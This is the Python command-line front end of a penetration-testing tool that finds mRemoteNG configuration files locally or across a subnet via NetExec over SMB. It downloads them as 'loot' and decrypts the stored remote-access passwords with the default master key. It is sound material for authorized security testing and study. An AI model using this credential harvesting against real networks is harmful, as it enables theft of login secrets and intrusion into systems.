"""Command-line interface for mremoteng-hunter."""

from __future__ import annotations

import csv
import json
import sys

import click
from rich.console import Console
from rich.table import Table

from . import __version__
from .decrypt import DEFAULT_PASSWORD, DecryptionError
from .discover import local_scan, remote_spider
from .parser import ParsedFile, parse_file

console = Console()
err_console = Console(stderr=True)


def _render_table(parsed_files: list[ParsedFile]) -> None:
    table = Table(title="mRemoteNG credentials", show_lines=False)
    for col in ("source", "path", "name", "protocol", "host", "port",
                "domain", "username", "password"):
        table.add_column(col, overflow="fold")
    for pf in parsed_files:
        for c in pf.connections:
            pw = c.password if not c.error else f"[red]<{c.error}>[/red]"
            table.add_row(
                pf.source, c.path, c.name, c.protocol, c.hostname,
                c.port, c.domain, c.username, pw,
            )
    console.print(table)


def _flatten(parsed_files: list[ParsedFile]) -> list[dict]:
    rows = []
    for pf in parsed_files:
        for c in pf.connections:
            row = c.as_dict()
            row["source"] = pf.source
            rows.append(row)
    return rows


def _emit(parsed_files: list[ParsedFile], fmt: str) -> None:
    if fmt == "json":
        console.print_json(json.dumps(_flatten(parsed_files)))
    elif fmt == "csv":
        rows = _flatten(parsed_files)
        if not rows:
            return
        writer = csv.DictWriter(sys.stdout, fieldnames=list(rows[0].keys()))
        writer.writeheader()
        writer.writerows(rows)
    else:
        _render_table(parsed_files)


@click.group(context_settings={"help_option_names": ["-h", "--help"]})
@click.version_option(__version__)
def cli() -> None:
    """Discover and decrypt mRemoteNG stored credentials.

    Authorized penetration testing, CTF, and lab use only.
    """


@cli.command()
@click.argument("files", nargs=-1, required=True, type=click.Path(exists=True))
@click.option("-p", "--password", default=DEFAULT_PASSWORD,
              help="Custom master password (default: mR3m).")
@click.option("-i", "--iterations", type=int, default=None,
              help="Override KDF iterations (default: read from file).")
@click.option("-f", "--format", "fmt",
              type=click.Choice(["table", "json", "csv"]), default="table")
def decrypt(files: tuple[str, ...], password: str, iterations: int | None, fmt: str) -> None:
    """Decrypt one or more confCons.xml files."""
    parsed: list[ParsedFile] = []
    for path in files:
        try:
            parsed.append(parse_file(path, password=password, iterations=iterations))
        except DecryptionError as exc:
            err_console.print(f"[red]{path}: {exc}[/red]")
        except Exception as exc:  # noqa: BLE001 - surface parse errors per file
            err_console.print(f"[red]{path}: parse error: {exc}[/red]")
    _emit(parsed, fmt)


@cli.command()
@click.option("--targets", help="nxc target spec (CIDR, range, host, file).")
@click.option("-u", "--username", help="SMB username (remote mode).")
@click.option("-p", "--password", help="SMB password (remote mode).")
@click.option("-d", "--domain", default=None, help="SMB domain.")
@click.option("-o", "--output", default="loot", help="Loot output dir.")
@click.option("--local", "local_roots", multiple=True,
              help="Local mode: root path(s) to scan. Repeatable.")
@click.option("--nxc-bin", default=None, help="Path/name of NetExec binary.")
@click.option("--nxc-arg", "nxc_args", multiple=True,
              help="Extra arg passed through to nxc. Repeatable.")
def discover(targets, username, password, domain, output, local_roots, nxc_bin, nxc_args):
    """Find mRemoteNG config files locally or across a subnet (NetExec)."""
    if local_roots or not targets:
        result = local_scan(list(local_roots) or None)
        if not result.files:
            err_console.print("[yellow]No config files found.[/yellow]")
            return
        for f in result.files:
            console.print(str(f))
        return

    if not (username and password):
        raise click.UsageError("remote mode requires -u/--username and -p/--password")

    result = remote_spider(
        targets=targets, username=username, password=password, domain=domain,
        output_dir=output, nxc_bin=nxc_bin, extra_args=list(nxc_args) or None,
    )
    err_console.print(f"[dim]ran: {' '.join(result.command)}[/dim]")
    if not result.files:
        err_console.print("[yellow]No config files downloaded.[/yellow]")
        return
    for f in result.files:
        console.print(str(f))


@cli.command()
@click.option("--targets", required=True, help="nxc target spec.")
@click.option("-u", "--username", required=True)
@click.option("-p", "--password", required=True)
@click.option("-d", "--domain", default=None)
@click.option("-o", "--output", default="loot")
@click.option("--master-password", default=DEFAULT_PASSWORD,
              help="mRemoteNG master password for decryption (default: mR3m).")
@click.option("--nxc-bin", default=None)
@click.option("-f", "--format", "fmt",
              type=click.Choice(["table", "json", "csv"]), default="table")
def run(targets, username, password, domain, output, master_password, nxc_bin, fmt):
    """Full chain: discover across a subnet, then decrypt everything found."""
    result = remote_spider(
        targets=targets, username=username, password=password, domain=domain,
        output_dir=output, nxc_bin=nxc_bin,
    )
    err_console.print(f"[dim]ran: {' '.join(result.command)}[/dim]")
    if not result.files:
        err_console.print("[yellow]No config files downloaded.[/yellow]")
        return

    parsed: list[ParsedFile] = []
    for f in result.files:
        if f.name == "mRemoteNG.settings":
            continue  # not a credential store
        try:
            parsed.append(parse_file(str(f), password=master_password))
        except Exception as exc:  # noqa: BLE001
            err_console.print(f"[red]{f}: {exc}[/red]")
    _emit(parsed, fmt)


if __name__ == "__main__":
    cli()
